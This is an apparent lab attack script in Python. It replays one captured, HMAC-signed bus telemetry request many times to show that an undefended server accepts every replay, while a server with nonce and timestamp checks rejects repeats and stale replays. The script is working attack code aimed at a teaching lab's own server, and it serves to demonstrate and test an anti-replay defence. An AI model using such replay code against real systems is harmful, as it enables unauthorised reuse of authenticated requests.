#!/usr/bin/env python3
"""Advanced attack - captured-packet replay.

Models an attacker who sniffed one *valid, signed* telemetry request off the LAN.
The attacker does NOT know the HMAC secret, so they cannot forge a new request --
but they can resend the captured bytes verbatim.

  * Against the open server: every replay is accepted (no anti-replay).
  * Against the defended server: the signature is valid and the timestamp may be
    fresh, so the FIRST replay can pass -- but every subsequent replay reuses the
    same nonce and is rejected, and once the freshness window closes, all replays
    are rejected.

The captured bytes are synthesized here (with the lab's dev secret) only to model
realistic sniffed traffic; the attacker then treats them as opaque bytes.

    python attacks/replay_attack.py --count 10
"""

from __future__ import annotations

import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from _client import AttackClient, base_arg_parser  # noqa: E402

from cybertransit.config import SETTINGS  # noqa: E402
from cybertransit.signing import signed_headers  # noqa: E402


def simulate_capture() -> tuple[bytes, dict[str, str]]:
    """Produce the exact bytes + headers a legitimate client would have sent.

    This stands in for a network capture: in the lab we synthesize one valid
    signed request so the replay demo is self-contained and deterministic.
    """
    body = json.dumps(
        {
            "bus_id": "307-A",
            "lat": 25.0417,
            "lon": 121.5436,
            "speed_kmh": 24.0,
            "status": "in_service",
            "timestamp": None,
        }
    ).encode()
    headers = signed_headers(SETTINGS.hmac_secret, SETTINGS.api_token, body)
    headers["content-type"] = "application/json"
    return body, headers


def run(server: str | None, count: int, stale_after: float | None) -> None:
    atk = AttackClient(server, authenticated=False)
    body, headers = simulate_capture()
    print(f"[*] captured 1 valid signed request (nonce={headers['x-nonce'][:8]}...), "
          f"replaying it {count} times\n")

    accepted = rejected = 0
    try:
        for i in range(1, count + 1):
            if stale_after is not None and i == count:
                print(f"    ... waiting {stale_after}s to let the freshness window close ...")
                time.sleep(stale_after)
            r = atk.send_raw(body, headers)
            verdict = "accepted" if r.status_code < 400 else f"rejected ({r.status_code})"
            if r.status_code < 400:
                accepted += 1
            else:
                rejected += 1
            print(f"    replay {i:>2} -> {verdict}")
        print(f"\n[*] {accepted} accepted / {rejected} rejected across {count} replays")
    finally:
        atk.close()


def main() -> None:
    p = base_arg_parser(__doc__ or "captured-packet replay")
    p.add_argument("--count", type=int, default=10)
    p.add_argument(
        "--stale-after",
        type=float,
        default=None,
        dest="stale_after",
        help="sleep this many seconds before the final replay to show expiry",
    )
    args = p.parse_args()
    run(args.server, args.count, args.stale_after)


if __name__ == "__main__":
    main()
